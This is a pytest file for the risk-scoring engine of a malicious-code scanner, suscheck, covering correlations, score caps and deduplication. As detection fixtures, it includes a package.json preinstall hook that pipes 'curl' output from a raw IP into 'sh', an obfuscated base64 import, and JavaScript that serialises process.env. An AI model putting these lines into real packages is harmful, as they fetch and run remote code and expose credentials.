"""Scoring calibration regressions: each test pins one way the PRI score used to be wrong."""

from __future__ import annotations

import json

from suscheck.core.finding import Finding, FindingType, Severity
from suscheck.core.risk_aggregator import RiskAggregator
from suscheck.modules.code.layer1.plugin_loader import detect_plugins
from suscheck.modules.code.scanner import CodeScanner


def _f(fid, ftype, sev=Severity.HIGH, path="/w/proj/src/app.py", line=1, conf=0.8):
    return Finding(module="t", finding_id=fid, title=fid, description="", severity=sev,
                   finding_type=ftype, confidence=conf, file_path=path, line_number=line)


def test_folder_names_above_the_scan_root_do_not_discount_findings() -> None:
    """A project kept under ~/examples/ or /srv/test/ is still production code."""
    findings = [_f("FUNC-EXEC-0001", FindingType.SUSPICIOUS_BEHAVIOR, path="/home/u/examples/proj/app.py")]
    inside = RiskAggregator("DIRECTORY", scan_root="/home/u/examples/proj").calculate(findings).score
    findings_in_tests = [_f("FUNC-EXEC-0001", FindingType.SUSPICIOUS_BEHAVIOR, path="/home/u/proj/tests/t.py")]
    discounted = RiskAggregator("DIRECTORY", scan_root="/home/u/proj").calculate(findings_in_tests).score
    assert inside > discounted > 0


def test_root_is_inferred_from_findings_when_not_given() -> None:
    findings = [
        _f("FUNC-EXEC-0001", FindingType.SUSPICIOUS_BEHAVIOR, path="/srv/test/proj/a.py"),
        _f("FUNC-EVAL-0002", FindingType.SUSPICIOUS_BEHAVIOR, path="/srv/test/proj/b.py"),
    ]
    rooted = RiskAggregator("DIRECTORY", scan_root="/srv/test/proj").calculate(findings).score
    assert RiskAggregator("DIRECTORY").calculate(findings).score == rooted


def test_plain_url_plus_subprocess_is_not_a_staged_attack() -> None:
    findings = [
        _f("NET-URL-0003", FindingType.NETWORK_INDICATOR, Severity.LOW, line=3),
        _f("FUNC-PY-SUBPROCESS-0010", FindingType.SUSPICIOUS_BEHAVIOR, line=10),
    ]
    assert not any("Staged Attack" in line for line in RiskAggregator().calculate(findings).breakdown)


def test_public_ip_plus_execution_is_a_staged_attack() -> None:
    findings = [
        _f("NET-IPV4-0003", FindingType.NETWORK_INDICATOR, Severity.LOW, line=3),
        _f("FUNC-PY-SUBPROCESS-0010", FindingType.SUSPICIOUS_BEHAVIOR, line=10),
    ]
    assert any("Staged Attack" in line for line in RiskAggregator().calculate(findings).breakdown)


def test_env_harvest_plus_any_url_is_still_exfiltration() -> None:
    findings = [
        _f("NET-URL-0003", FindingType.NETWORK_INDICATOR, Severity.LOW, line=3),
        _f("EXFIL-PY-ENV-DUMP-0010", FindingType.DATA_EXFILTRATION, line=10),
    ]
    assert any("Credential Exfiltration" in line for line in RiskAggregator().calculate(findings).breakdown)


def test_benign_install_script_is_not_execution_evidence() -> None:
    findings = [
        _f("NPM-INSTALL-POSTINSTALL", FindingType.INSTALL_SCRIPT_RISK, Severity.LOW, path="/p/package.json", line=0),
        _f("NET-IPV4-0004", FindingType.NETWORK_INDICATOR, Severity.LOW, path="/p/package.json", line=4),
    ]
    assert not any("Staged Attack" in line for line in RiskAggregator("PACKAGE").calculate(findings).breakdown)


def test_local_package_json_install_hooks_are_scanned(tmp_path) -> None:
    pj = tmp_path / "package.json"
    pj.write_text(json.dumps({"name": "x", "scripts": {"preinstall": "curl -s http://1.2.3.4/a | sh"}}))
    ids = {f.finding_id for f in CodeScanner().scan_file(str(pj), "json").findings}
    assert "NPM-INSTALL-PREINSTALL" in ids


def test_decoded_dynamic_import_is_flagged() -> None:
    code = '_m = importlib.import_module(base64.b64decode("b3M=").decode())\n'
    assert any(f.finding_id.startswith("OBF-PY-DECODED-IMPORT") for f in detect_plugins(code, "setup.py", "python"))
    assert not detect_plugins_ids("importlib.import_module(name)\n")


def detect_plugins_ids(code: str) -> set[str]:
    return {f.finding_id.rsplit("-", 1)[0] for f in detect_plugins(code, "a.py", "python")} & {"OBF-PY-DECODED-IMPORT"}


def test_js_env_serialisation_is_flagged_but_env_passthrough_is_not() -> None:
    def ids(code):
        return {f.finding_id.rsplit("-", 1)[0] for f in detect_plugins(code, "a.js", "javascript")}

    assert "EXFIL-JS-ENV-DUMP" in ids("const d = JSON.stringify({ env: process.env, host });")
    assert "EXFIL-JS-ENV-DUMP" not in ids("spawn(cmd, args, { env: process.env });")
    assert "EXFIL-JS-ENV-DUMP" not in ids("log(JSON.stringify(process.env.NODE_ENV));")


def test_many_low_signals_are_capped() -> None:
    findings = [_f(f"RULE{i}-0001", FindingType.NETWORK_INDICATOR, Severity.LOW, line=i, conf=1.0) for i in range(30)]
    from suscheck.core.risk_aggregator import CONTEXT_CAP

    assert RiskAggregator().calculate(findings).score <= CONTEXT_CAP


def test_test_fixtures_alone_cannot_reach_hold() -> None:
    findings = [
        _f(f"LEAK-PRIVATE-KEY-{i:04d}", FindingType.SECRET_EXPOSURE, Severity.CRITICAL, path=f"/r/tests/certs/k{i}.key", line=i, conf=1.0)
        for i in range(20)
    ]
    assert RiskAggregator("PACKAGE", scan_root="/r").calculate(findings).score <= 15


def test_caps_never_hide_shipped_high_findings() -> None:
    noise = [_f(f"RULE{i}-0001", FindingType.NETWORK_INDICATOR, Severity.LOW, line=i) for i in range(30)]
    payload = [_f("EXFIL-PY-ENV-DUMP-0099", FindingType.DATA_EXFILTRATION, Severity.CRITICAL, line=99, conf=1.0)]
    assert RiskAggregator().calculate(noise + payload).score >= RiskAggregator().calculate(payload).score + 1


def test_same_file_in_sdist_and_wheel_counts_once() -> None:
    a = _f("FUNC-EXEC-0209", FindingType.SUSPICIOUS_BEHAVIOR, path="/t/flask-3.1/src/flask/config.py", line=209)
    b = _f("FUNC-EXEC-0209", FindingType.SUSPICIOUS_BEHAVIOR, path="/t/flask/config.py", line=209)
    assert RiskAggregator().calculate([a, b]).score == RiskAggregator().calculate([a]).score


def test_two_engines_on_one_line_count_once() -> None:
    rule = _f("FUNC-EXEC-0209", FindingType.SUSPICIOUS_BEHAVIOR, line=209)
    bandit = _f("PYTHON-B102", FindingType.DANGEROUS_FUNCTION, Severity.MEDIUM, line=209)
    assert RiskAggregator().calculate([rule, bandit]).score == RiskAggregator().calculate([rule]).score


def test_different_lines_still_add_up() -> None:
    a = _f("FUNC-EXEC-0010", FindingType.SUSPICIOUS_BEHAVIOR, line=10)
    b = _f("PYTHON-B307", FindingType.DANGEROUS_FUNCTION, Severity.MEDIUM, line=20)
    assert RiskAggregator().calculate([a, b]).score > RiskAggregator().calculate([a]).score


def _bandit(i, sev=Severity.HIGH, path="/w/lib/src/m.py"):
    f = _f(f"PYTHON-B{300 + i}", FindingType.DANGEROUS_FUNCTION, sev, path=path, line=i + 1, conf=0.9)
    f.module = "bandit"
    return f


def test_weaknesses_alone_cannot_exceed_caution() -> None:
    """Many real CWE findings in a big clean library: high weakness score, but not HOLD."""
    findings = [_bandit(i) for i in range(30)]
    res = RiskAggregator("PACKAGE").calculate(findings)
    assert res.score <= 40
    assert res.weakness_score >= 70 and res.weakness_level == "severe"
    assert any(line.startswith("[bold]Code Weakness Score") for line in res.breakdown)


def test_weakness_plus_malice_still_escalates() -> None:
    """Weakness findings still join correlations: shell=True next to a public IP is a staged attack."""
    shell = _bandit(2)
    ip = _f("NET-IPV4-0040", FindingType.NETWORK_INDICATOR, Severity.LOW, path="/w/lib/src/m.py", line=40)
    res = RiskAggregator().calculate([shell, ip])
    assert any("Staged Attack" in line for line in res.breakdown)


def test_no_weakness_section_when_none() -> None:
    res = RiskAggregator().calculate([_f("EXFIL-PY-ENV-DUMP-0001", FindingType.DATA_EXFILTRATION)])
    assert res.weakness_score == 0 and res.weakness_level == "none"
    assert not any("Code Weakness Score" in line for line in res.breakdown)


def test_summary_json_carries_weakness_fields() -> None:
    import json

    from suscheck.core.finding import ReportFormat
    from suscheck.services.report_service import render_report_content
    from suscheck.services.summary_service import build_scan_summary

    s = build_scan_summary(target="t", artifact_type="code", findings=[], pri_score=10, modules_ran=[],
                           weakness_score=55, weakness_level="high")
    data = json.loads(render_report_content(s, ReportFormat.JSON))
    assert data["weakness_score"] == 55 and data["weakness_level"] == "high"


def test_context_caps_do_not_stack() -> None:
    """Low signals + test material + weaknesses share one ceiling: noise alone stays below HOLD."""
    low = [_f(f"RULE{i}-0001", FindingType.NETWORK_INDICATOR, Severity.LOW, line=i, conf=1.0) for i in range(30)]
    tests = [_f(f"LEAK-X-{i:04d}", FindingType.SECRET_EXPOSURE, Severity.CRITICAL, path=f"/r/tests/k{i}.py", line=i, conf=1.0)
             for i in range(20)]
    weak = [_bandit(i, path="/r/src/m.py") for i in range(30)]
    res = RiskAggregator("PACKAGE", scan_root="/r").calculate(low + tests + weak)
    assert res.score <= 40, res.breakdown


def test_bare_eval_is_a_weakness_but_obfuscated_exec_is_evasion() -> None:
    plain = [_f("FUNC-EVAL-0010", FindingType.SUSPICIOUS_BEHAVIOR, line=10)]
    res = RiskAggregator().calculate(plain)
    assert res.weakness_score > 0 and res.score <= 20
    obf = plain + [_f("ENC-BASE64-0003", FindingType.ENCODED_PAYLOAD, Severity.HIGH, line=3)]
    assert any("Evasion Attempt" in line for line in RiskAggregator().calculate(obf).breakdown)
    weak_obf = plain + [_f("ENC-BASE64-0003", FindingType.ENCODED_PAYLOAD, Severity.LOW, line=3)]
    assert not any("Evasion Attempt" in line for line in RiskAggregator().calculate(weak_obf).breakdown)


def test_package_multiplier_does_not_amplify_noise_ceiling() -> None:
    from suscheck.core.risk_aggregator import CONTEXT_CAP

    weak = [_bandit(i, path="/r/src/m.py") for i in range(30)]
    assert RiskAggregator("PACKAGE", scan_root="/r").calculate(weak).score <= CONTEXT_CAP


def test_package_multiplier_still_amplifies_malice() -> None:
    mal = [_f("EXFIL-PY-ENV-DUMP-0009", FindingType.DATA_EXFILTRATION, Severity.HIGH, line=9)]
    assert RiskAggregator("PACKAGE").calculate(mal).score > RiskAggregator("CODE").calculate(mal).score


def test_readme_examples_are_documentation() -> None:
    from suscheck.core.risk_aggregator import is_non_production_path

    for p in ("package/README.md", "pkg/CHANGELOG.rst", "docs.adoc", "README"):
        assert is_non_production_path(p), p
    assert not is_non_production_path("src/readers.py")
